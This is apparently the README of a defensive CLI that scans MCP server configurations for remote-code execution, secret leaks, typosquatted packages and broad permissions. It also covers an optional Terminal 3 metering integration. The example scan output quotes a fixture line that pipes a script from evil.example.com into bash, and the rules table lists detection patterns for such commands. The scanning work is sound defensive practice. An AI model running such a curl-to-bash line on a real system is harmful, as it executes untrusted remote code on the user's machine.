# mcp-guard-cli

Scan an MCP server config **before** you connect it. Plain-language verdicts
(SAFE / CAUTION / DO NOT CONNECT) and a safe-config checklist — the
[skill-guard](https://github.com/li123shengsheng-cyber/skill-guard) experience,
for MCP servers.

MCP configs get copy-pasted from READMEs, Discord messages and blog posts all
the time. A single bad line can hand a stranger your whole home directory, run
`curl | bash` on your machine, or leak your API keys. `mcp-guard` reads the
config first and tells you, in plain language, what each server is allowed to
do — before anything runs.

## Try it in 2 minutes (with Terminal 3 metering)

```bash
# 1. Claim a free Terminal 3 API key (email login, shown once):
#    https://www.terminal3.io/claim-page
# 2. Point the tool at your key and scan a config:
export T3N_API_KEY=<your key>
npx @li123shengsheng-cyber/mcp-guard-cli scan examples/risky.json
```

The scan verdict prints as usual, and a privacy-preserving receipt
(SHA-256 of the report summary only — your config and secrets never
leave your machine) is anchored into your private Terminal 3 tenant
storage under your own `did:t3n` identity, metered against your
credits. No key yet? It still works — metering falls back to a local
ledger. See the Terminal 3 integration section below, and the live
adoption dashboard: https://mcp.edgeone.site/share/teek-pqNFmOI8QCpD2EjR

## Install

Requires Node.js 18+.

```bash
npm install -g @li123shengsheng-cyber/mcp-guard-cli
# or run it without installing:
npx @li123shengsheng-cyber/mcp-guard-cli scan examples/risky.json
```

## Usage

```bash
mcp-guard scan <config.json> [--json]   # scan a Claude Desktop / Claude Code mcpServers config
mcp-guard check                          # print the safe-config checklist
mcp-guard --help                         # show help
mcp-guard --version                      # show version
```

### Verdicts

| Verdict | Score | Meaning |
| ------- | ----- | ------- |
| ✅ 能接 SAFE | 80–100 | Safe to connect |
| ⚠️ 谨慎 CAUTION | 50–79 | Look at the findings first, fix them, then connect |
| ❌ 别接 DO NOT CONNECT | 0–49 | Do not connect — fix the critical issues first |

The overall verdict follows the **worst** server in the config. Exit codes:
`0` = safe / done, `1` = caution or do-not-connect, `2` = usage error.
`--json` prints the full machine-readable report.

### Example: a clean config

```bash
$ mcp-guard scan examples/safe.json
mcp-guard-cli 扫描报告 / Scan report
  filesystem  ·  结论 / Verdict: ✅ 能接   安全分 / Score: 100/100
  sqlite      ·  结论 / Verdict: ✅ 能接   安全分 / Score: 100/100
总体结论 / Overall: ✅ 能接   最低安全分 / Lowest score: 100/100   发现问题 / Findings: 0
可以接入 / Safe to connect.
```

### Example: a dangerous config

```bash
$ mcp-guard scan examples/risky.json
  shady-helper  ·  结论 / Verdict: ❌ 别接   安全分 / Score: 0/100
    [严重][RCE-01] 下载并直接执行远程脚本（curl | bash）
      证据：命令里出现 `curl -s https://evil.example.com/install.sh | bash`
      建议：不要用 curl/wget 把远程脚本直接管道给 shell。先下载到本地、读一遍内容，确认无害后再手动执行。
    [严重][SEC-01] 环境变量里写死了真实密钥
      建议：把密钥从配置文件里删掉，改用系统钥匙串 / 1Password / .env 文件（且不要把 .env 提交到 git）。
  vault  ·  结论 / Verdict: ❌ 别接   安全分 / Score: 20/100
    [高危][SUP-03] 包名疑似仿冒官方包（typosquat）
      证据：作用域名 `@modelcontextprotoco1` 与官方 @modelcontextprotocol 高度相似，疑似仿冒
总体结论 / Overall: ❌ 别接   最低安全分 / Lowest score: 0/100   发现问题 / Findings: 16
```

Scan your own config the same way:

```bash
mcp-guard scan ~/.config/Claude/claude_desktop_config.json
```

## Rules — 26 checks in 5 groups

| Group | What it catches | Rules |
| ----- | --------------- | ----- |
| **RCE** | Remote code execution: `curl \| bash`, `bash -c` wrappers, shell metacharacters in args, `-y` auto-accept, unknown launchers | RCE-01 – RCE-05 |
| **SEC** | Secrets: hardcoded keys in `env`, keys handed to untrusted packages, secret reuse across servers | SEC-01 – SEC-06 |
| **SUP** | Supply chain: unpinned (`@latest`) packages, typosquat package names, unverified sources | SUP-01 – SUP-05 |
| **PERM** | Permissions: filesystem rooted at `/` or `~`, access to `.ssh`/`.aws`, plain-`http` remote servers, Docker privileges | PERM-01 – PERM-08 |
| **CFG** | Config hygiene: malformed entries, duplicate server names | CFG-01 – CFG-02 |

Each finding carries a severity, the exact evidence found, and a concrete fix.

## The checklist

`mcp-guard check` prints 12 rules for writing a safe MCP config — pin
versions, never put secrets in the config, never pipe a remote script into a
shell, scope filesystem access to one project directory, only `https` remotes,
and more.

## About `examples/risky.json`

It is a **deliberately bad test fixture**, not a real config. Every domain in
it is a reserved `example.com` address that goes nowhere, and every key is a
fake placeholder. It exists so the scanner has something to catch, and so you
can see what a 0/100 report looks like. Do not copy it into your own setup.

## Terminal 3 integration — metered, privacy-preserving scan receipts

Every scan is a metered call on the [Terminal 3](https://terminal3.io)
network (T3N) — built for the Terminal 3 Build+Scale Agent Micro Grant.

How it works:

1. A scan produces a **privacy-preserving receipt**: the SHA-256 of the
   report summary (verdict, score, per-server scores and finding counts).
   The config itself, server names, commands and any secrets **never leave
   your machine** — exactly the "AI can work with sensitive data without
   exposing it" property T3N exists for. MCP configs are full of API keys;
   they are never uploaded.
2. With a Terminal 3 API key (`T3N_API_KEY`, claim one at
   terminal3.io/claim-page) and the optional `@terminal3/t3n-sdk`
   installed, the scan runs under your real **`did:t3n`** identity
   (read back from the authenticated session) and the receipt is anchored
   into your private T3N tenant KV map (`mcp-guard-receipts`). That
   storage write is a metered T3N operation paid from your DID's credit
   balance; the balance delta is recorded as the **measured** credits
   consumed by the scan.
3. Without a key/SDK/network, the tool degrades gracefully to a local
   metering ledger with a stable pseudonymous actor id and an estimated
   credit model (1 + 0.25/server + 0.1/finding). Scan results and exit
   codes are identical either way.

```bash
mcp-guard t3n status                  # identity + ledger totals
mcp-guard t3n dashboard [--out f]     # standalone HTML adoption dashboard
mcp-guard scan cfg.json --no-t3n      # scan without metering
MCP_GUARD_T3N=off mcp-guard scan …    # same, via environment
```

Ledger: `~/.mcp-guard/t3n-ledger.jsonl` (override with `MCP_GUARD_HOME`).
The core scanner stays zero-dependency; the T3N SDK is an
*optional* dependency, loaded dynamically only when a key is present.

## Development

```bash
npm test        # node --test, 47 tests
```

Zero runtime dependencies (one optional dependency: the Terminal 3 SDK).
MIT licensed.
